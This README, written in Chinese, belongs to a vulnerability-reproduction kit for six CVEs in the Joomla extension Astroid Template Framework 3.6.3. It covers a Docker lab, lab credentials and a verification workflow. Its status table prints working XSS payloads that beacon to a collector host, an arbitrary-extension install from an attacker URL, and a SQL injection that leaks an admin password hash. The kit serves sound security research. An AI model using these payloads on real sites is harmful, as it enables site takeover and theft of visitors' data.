# Astroid Template Framework 3.6.3（Joomla 扩展）漏洞复现交付（6 条 CVE）

本目录是 **Astroid Template Framework 3.6.3**（Joomla 扩展 `plg_astroid` + `librarie astroid` + `mod_astroid_layout`）
的 canonical 交付根目录，由原 `astroid_3.6.3` / `astroid_3.6.3_r2` / `astroid_3.6.3_r3` 三个同产品同版本目录合并而来：
**单一 repro 镜像（一个 digest）**同时覆盖全部 6 条 CVE，每条都在最终镜像 digest 上重新跑过 `repro-verify.sh`
（新抓 PCAP、nonce 绑定）。每条结论写在 `REPORT-<ID>.md`，本文件只做导航。

| CVE | 摘要 | 镜像内入口/角色 | 报告 |
|---|---|---|---|
| CVE-2026-154612 | Dynamic Content 布局 SQL 注入（`mod_astroid_layout` 可在无 manage-templates 权限时保存） | `moduleedit` 后台账号（com_modules 仅限，无 com_templates） | `REPORT-CVE-2026-154612.md` |
| CVE-2026-154611 | 模板安装器（`com_ajax&astroid=installTemplate`）任意下载 URL / 任意扩展安装 | `tplmgr` 后台账号（com_templates 仅限，无 com_installer） | `REPORT-CVE-2026-154611.md` |
| CVE-2026-154646 | `Document::getBodyClass()` 反射型 XSS（`view` 参数注入 `<body>` 属性） | 未认证；容器内 headless Chromium 受害者 | `REPORT-CVE-2026-154646.md` |
| CVE-2026-154645 | 作者框 / Open Graph / 文章类型存储型 XSS（`astroid_author_aboutme` `filter="raw"`） | `admin` 后台保存；headless Chromium 访客 | `REPORT-CVE-2026-154645.md` |
| CVE-2026-154644 | 菜单项 custom code 字段存储型 XSS（`astroid_beforehead` `filter="raw"`） | 非超管 `menuedit`（Administrator 组，com_menus core.admin） | `REPORT-CVE-2026-154644.md` |
| CVE-2026-154648 | Astroid 媒体管理器 SVG 上传存储型 XSS | `admin`（core.manage com_media + com_templates） | `REPORT-CVE-2026-154648.md` |

全部 6 条均在 4.0.0 修复；本镜像同时提供 3.6.3（目标）与 4.0.0（修复对照）。

## 目录

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（单一镜像 digest、外部 tar sha256/字节数、6 条 CVE 结论、nonce、pcap 哈希/帧数、`slimming` 审计） |
| `REPORT-CVE-2026-1546{11,12,44,45,46,48}.md` | 逐条复现报告（结论 **PASS**，含判定依据、对照、边界） |
| `poc/cve-2026-1546{11,12,44,45,46,48}.py` | 可独立运行的 PoC（末行 `REPRO_VERDICT: ...`） |
| `evidence/CVE-2026-1546{11,12,44,45,46,48}.pcap` | 6 条真实抓包（含各自 nonce；帧数见 `MANIFEST.json`） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |
| `docs/CVE-2026-154612-nvd-candidates.md`、`docs/CVE-2026-154645-nvd-candidates.md`、`docs/CVE-2026-154646-nvd-candidates.md` | NVD/CVE.org 扩展检索候选记录（保留原三个目录各自的候选文档） |

复现状态：

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-154612 | PASS | 265 | evidence/CVE-2026-154612.pcap | poc/cve-2026-154612.py | REPORT-CVE-2026-154612.md | as moduleedit (com_templates 403) saved mod_astroid_layout via com_modules module.save with dynamic-content alias injection; GET / rendered the Joomla admin bcrypt hash $2y$10$GWbHdJowf2qK8XQ7UWTe9uHisWOPh7svIn4csQmkqdhYvUe4e3vXm; patched 4.0.0 stored no layout and leaked nothing |
| CVE-2026-154611 | PASS | 207 | evidence/CVE-2026-154611.pcap | poc/cve-2026-154611.py | REPORT-CVE-2026-154611.md | as tplmgr (com_installer 403, com_templates 200) POST com_ajax&astroid=installTemplate with url=http://172.17.0.1:34701/com_astroidpoc.zip answered status=success; the target downloaded the attacker zip and the installed component /components/com_astroidpoc/astroidpoc.php echoed the nonce; patched 4.0.0 refused and installed nothing |
| CVE-2026-154646 | PASS | 1117 | evidence/CVE-2026-154646.pcap | poc/cve-2026-154646.py | REPORT-CVE-2026-154646.md | 3.6.3 option=com_ajax&view=<crafted>&format=html returned HTTP 200 with body tag '<body class="site astroid-framework com-ajax view-featured" onload="window.__astroid_xss=1;new Image().src=\'http://172.17.0.1:38088/b?n=RV-68ea8af4ce9b17974b7bd110&f=onload\'" layout-default guest-user astroid-header-hori'; headless Chromium victim executed injected onload (window.__astroid_xss=1, onload_attr="window.__astroid_xss=1;new Image().src='http://172.17.0.1:38088/b?n=RV-68ea8af4ce9b17974b7bd110&f=onload'") and beaconed nonce RV-68ea8af4ce9b17974b7bd110 from 172.17.0.4; 4.0.0 control rendered sanitised class '<body class="site astroid-framework com-ajax view-featuredonloadwindow.__astroid_xss1newImage.srchttp172.17.0.138088bnRV-68ea8af4ce9b17974b7bd110fonload layout-', no execution, no beacon; baseline no execution |
| CVE-2026-154645 | PASS | 1318 | evidence/CVE-2026-154645.pcap | poc/cve-2026-154645.py | REPORT-CVE-2026-154645.md | admin POST user.save with jform[params][astroid_author_aboutme]=<script>window.__astroid_xss=1;new Image().src='http://172.17.0.1:38089/x?n=RV-4743e09eaea226e1abdbbbfb&f=authorbox'</script> on 3.6.3 stored the script raw (filter=raw) and the guest article page rendered <p class="author-description"><script>... (snippet '>\n      </div>\n               <p class="author-description"><script>window.__astroid_xss=1;new Image().src=\'http://172.17.0.1:38089/x?n=RV-4743e09eaea226e1abdbbbfb&f=authorbox\'</sc'); headless Chromium guest executed it (window.__astroid_xss=1) and beaconed nonce RV-4743e09eaea226e1abdbbbfb from 172.17.0.4; 4.0.0 control stored a sanitised aboutme and served no executable script, no execution, no beacon; baseline no execution |
| CVE-2026-154644 | PASS | 1412 | evidence/CVE-2026-154644.pcap | poc/cve-2026-154644.py | REPORT-CVE-2026-154644.md | non-Super-User actor menuedit (group Administrator, com_menus core.admin) POST com_menus item.save on 3.6.3 with jform[params][astroid_beforehead]=<script>window.__menu_xss=1;new Image().src="http://172.17.0.1:38090/x?n=RV-e943d7fdad2b503927961498&f=menuitem"</script> -> 'Menu item saved.'; guest front page /index.php?Itemid=101 rendered the raw script in <head> (snippet '"http://127.0.0.1:18180/index.php","name":"Home"}}]}</script>\n <!-- joomla head -->\n    <!-- head styles -->\n   <script>window.__menu_xss=1;new Image().src="http://172.17.0.1:38090/x?n=RV-e943d7fdad2b'); headless Chromium guest executed it (window.__menu_xss=1) and beaconed nonce RV-e943d7fdad2b503927961498 from 172.17.0.5; 4.0.0 control discarded the custom code for the same actor (no script in page, no execution, no beacon); baseline no execution |
| CVE-2026-154648 | PASS | 309 | evidence/CVE-2026-154648.pcap | poc/cve-2026-154648.py | REPORT-CVE-2026-154648.md | admin multipart POST /administrator/index.php?option=com_ajax&astroid=media&action=upload&media=images with file=astroidpoc-RV-31ee47ffef27554ed097e535-1798291774.svg containing <script>window.__svg_xss=1;new Image().src='http://172.17.0.1:38091/x?n=RV-31ee47ffef27554ed097e535'</script> on 3.6.3 answered '{"status":"success","code":200,"data":{"filepath":"\\/var\\/www\\/html\\/images\\/astroidpoc-RV-31ee47ffef27554ed097e535-1798291774.svg","filename":"astroidpoc-RV-31'; guest GET http://127.0.0.1:18180/images/astroidpoc-RV-31ee47ffef27554ed097e535-1798291774.svg returned HTTP 200 image/svg+xml with the raw script; headless Chromium guest executed it (window.__svg_xss=1) and beaconed nonce RV-31ee47ffef27554ed097e535 from 172.17.0.4; 4.0.0 control rejected the identical upload ('{"status":"error","code":0,"message":"This file type is not supported."}'), SVG URL stayed 404, no execution, no beacon; baseline 404 no execution |

总计 6 条：PASS=6 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 镜像（单一 repro 镜像，覆盖全部 6 条 CVE）

- 镜像 tag：`astroid:3.6.3`（本地构建另有带部署命名空间前缀的别名，两者 digest 相同；交付物不写前缀）。
  镜像 digest（`MANIFEST.json` `image.digest`）：
  `sha256:b3f1f50fbf862847d980fdd89afae613721d4a95100f52f9b0ef902cbee17c66`
- 导入（校验和以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，无伴生 `.tar.sha256`）：
  ```bash
  # <外部 tar 文件> = 外部 tar 目录（与交付目录同级/由 --tar-dir 指定）中 sha256 等于
  # MANIFEST.json image.tar_sha256 且字节数等于 image.tar_bytes 的 .tar 文件
  sha256sum <外部 tar 目录>/*.tar      # 找到与 MANIFEST tar_sha256/tar_bytes 匹配的那一个
  docker load -i <外部 tar 文件>
  docker image inspect --format '{{.Id}}' astroid:3.6.3
  #   -> sha256:b3f1f50fbf862847d980fdd89afae613721d4a95100f52f9b0ef902cbee17c66
  ```
- 内容：debian:bookworm-slim + apache2 + PHP 8.2 + MariaDB 10.11；Joomla 5.4.12 官方完整包；
  Astroid Framework 3.6.3（官方发布包）与 4.0.0（修复对照）；免费模板 `astroid_three`；
  自写替身插件 `plg_astroidpro`（见下）；headless Chromium + chromedriver（9515，供 XSS PoC 的受害者浏览器）。
  数据库随镜像落盘。
- 三个服务（同一镜像、容器内监听）：

  | 容器端口 | DocumentRoot | 服务/版本 | 用途 |
  |---|---|---|---|
  | 80 | `/var/www/html` | Astroid **3.6.3** | 受害目标 |
  | 8080 | `/var/www/html-fixed` | Astroid **4.0.0** | 修复版对照 |
  | 9515 | — | chromedriver（驱动容器内 headless Chromium） | XSS PoC 受害者浏览器 |

- 启动（建议只绑 127.0.0.1；端口可自选；容器内无任何特权，不需要 `--privileged` / `--network host` / `--cap-add`）：
  ```bash
  docker run -d --name astroid-lab \
    -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 \
    -p 172.17.0.1:18180:80 -p 172.17.0.1:18181:8080 \
    -p 127.0.0.1:39525:9515 \
    astroid:3.6.3
  # 约 10-15 秒后就绪
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18180/   # 200
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18181/   # 200
  curl -sS --noproxy '*' http://127.0.0.1:39525/status | head -c 80                   # ChromeDriver ready
  ```
  `172.17.0.1` 是默认 docker bridge 网关：容器内 Chromium 经它访问宿主机发布端口上的两个站点和 PoC 的
  collector（38088–38091），这样「浏览器 → 站点 / collector」流量经过宿主 `docker0`，可被 `dumpcap -i any`
  抓到（PoC 的 `--gateway` 默认自动读取；网关不同请显式给 `--gateway <IP>` 并相应调整 `-p` 映射与抓包 filter）。
- 默认凭据（实验用，**弱口令**，严禁原样用于任何对外/不可信环境）：
  - Joomla 超级管理员：`admin` / `JoomlaAdmin#2026`（后台 `/administrator/`）
  - 窄权限 LAB 账号：
    - `moduleedit` / `ModEdit#2026` —— `com_modules` 管理/编辑，无 `com_templates`/`com_installer`（CVE-2026-154612）
    - `tplmgr` / `TplMgr#2026` —— `com_templates` manage，无 `com_installer`（CVE-2026-154611）
    - `menuedit` / `TplMgr#2026` —— 用户组 Administrator（com_menus core.admin，非 Super User）；
      该账号由 CVE-2026-154644 的 PoC `ensure_actor()` 幂等以 SQL 克隆 `tplmgr` 建立（后台新建用户表单在本 lab 返回 500）
  - 数据库：库 `joomla`（对照站 `joomla_fixed`），容器内 `mysql -uroot`（unix socket）或 `joomla` 用户。

### 重要：Astroid Pro 依赖（CVE-2026-154612）

免费 framework 的 Dynamic Content 渲染被 `Astroid\Helper\Helper::isPro()`（`defined('ASTROID_PRO')`）门控，
该常量由付费的 Astroid Pro 插件定义。为让该路径可达，本 lab 安装了自写极小替身插件 `plg_astroidpro`
（仅 `define('ASTROID_PRO','1.3.1')` 与 `ASTROID_PRO_PATH`，不改 framework 代码）。
**未装 Astroid Pro（或等价常量）的纯免费版下，CVE-2026-154612 经 Dynamic Content 路径不可达。**
其它 5 条不依赖该常量。详见各报告的「前置条件与边界」。

## 一键验证（6 条；每条前都重建容器，得到干净状态）

```bash
export KIT=/path/to/vul/kit
IMG=astroid:3.6.3

run_fresh() {  # $1 = 容器名
  docker rm -f "$1" 2>/dev/null
  docker run -d --name "$1" \
    -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 \
    -p 172.17.0.1:18180:80 -p 172.17.0.1:18181:8080 \
    -p 127.0.0.1:39525:9515 "$IMG"
  sleep 14
}

# CVE-2026-154612（moduleedit 保存布局 → 前台首页泄漏管理员 bcrypt 哈希）
run_fresh astroid_merge_154612
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154612.py --cve CVE-2026-154612 \
    --target http://127.0.0.1:18180 --project . \
    --capture-filter "tcp port 18180 or tcp port 18181" --iface lo --force --update-manifest

# CVE-2026-154611（tplmgr 从攻击者 URL 安装任意组件 → 组件回显 nonce）
run_fresh astroid_merge_154611
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154611.py --cve CVE-2026-154611 \
    --target http://127.0.0.1:18180 --project . \
    --capture-filter "tcp port 18180 or tcp port 18181" --iface lo --force --update-manifest

# CVE-2026-154646（view 参数注入 onload → 容器内 Chromium 执行并回连 nonce）
run_fresh astroid_r2_cve154646
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154646.py --cve CVE-2026-154646 \
    --target http://127.0.0.1:18180 --project . \
    --capture-filter "tcp port 18180 or tcp port 18181" --timeout 200 --force --update-manifest

# CVE-2026-154645（admin 保存作者框 script → 访客文章页执行）
run_fresh astroid_r3_154645
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154645.py --cve CVE-2026-154645 \
    --target http://127.0.0.1:18180 --project . \
    --capture-filter "tcp port 18180 or tcp port 18181 or tcp port 38089" --timeout 240 --force --update-manifest

# CVE-2026-154644（menuedit 保存菜单项 custom code → 访客首页 <head> 执行）
# 注意：PoC 默认 --container astroid_r3_cve，容器名请用 astroid_r3_cve（ensure_actor 需要 docker exec）
run_fresh astroid_r3_cve
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154644.py --cve CVE-2026-154644 \
    --target http://127.0.0.1:18180 --project . \
    --capture-filter "tcp port 18180 or tcp port 18181 or tcp port 38090" --timeout 240 --force --update-manifest

# CVE-2026-154648（admin 上传含 <script> 的 SVG → 访客打开 SVG URL 执行）
run_fresh astroid_r3_154648
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154648.py --cve CVE-2026-154648 \
    --target http://127.0.0.1:18180 --project . \
    --capture-filter "tcp port 18180 or tcp port 18181 or tcp port 38091" --timeout 240 --force --update-manifest
```

说明：CVE-2026-154611 的 PoC 在宿主机 `0.0.0.0:<临时端口>` 提供 payload zip，容器经 docker bridge 网关
`172.17.0.1` 下载；若你的 docker 网关不是 `172.17.0.1`，加 `--attacker-host <网关IP>`（或 `--attacker-port <端口>`）。
该下载流量走 `docker0`，不在 `lo` 抓包内；PoC 通过「攻击者服务器命中记录 + 组件安装后可访问」断言。

## 已知现象 / 边界

- **每条 PoC 都要求干净的目标站状态**：重跑同一条前必须重建容器（154612 的布局写盘、154611 的组件安装、
  154645 的作者资料、154644 的菜单项 custom code、154648 上传的 SVG 都会留在目标站状态里；PoC 的基线断言
  要求「攻击前无泄漏 / 组件不存在 / SVG 404 / 无脚本执行」）。
- CVE-2026-154644 的 `menuedit` 账号不在镜像数据库里预置，由 PoC `ensure_actor()` 幂等创建（需容器名
  `astroid_r3_cve`，用 `docker exec mysql`）。
- 镜像内是实验室弱口令凭据，**严禁**原样暴露到公网或任何不可信网络；端口请只绑 127.0.0.1。默认 `-P`
  会发布到宿主全部接口，务必显式绑定 127.0.0.1。
- CVE-2026-154646 的 `option` 参数在本环境不可注入（与公告的差异见 `REPORT-CVE-2026-154646.md` §2/§7）。
- CVE-2026-154645 的 Open Graph / posttype 路径与 CVE-2026-154644 / 154648 的未测分支见各报告「边界与限制」；
  未做范围如实写在各报告，不暗示「默认全路径可打」。
- 本目录由三个原目录合并而来（原 `astroid_3.6.3` 的 2 条 + `_r2` 的 1 条 + `_r3` 的 3 条），全部 PASS 结论
  在同一最终镜像 digest 上重新验证，PCAP 均为本次重新抓包（原 nonce 保留复用，见 `MANIFEST.json`）。

## 门禁

```bash
bash "$KIT/scripts/clean-delivery.sh" <本目录> --tar-dir <外部 tar 目录>   # 末行：CLEAN_DELIVERY: PASS
bash "$KIT/scripts/delivery-check.sh" <本目录> --tar-dir <外部 tar 目录>   # 末行：DELIVERY_CHECK: PASS
```
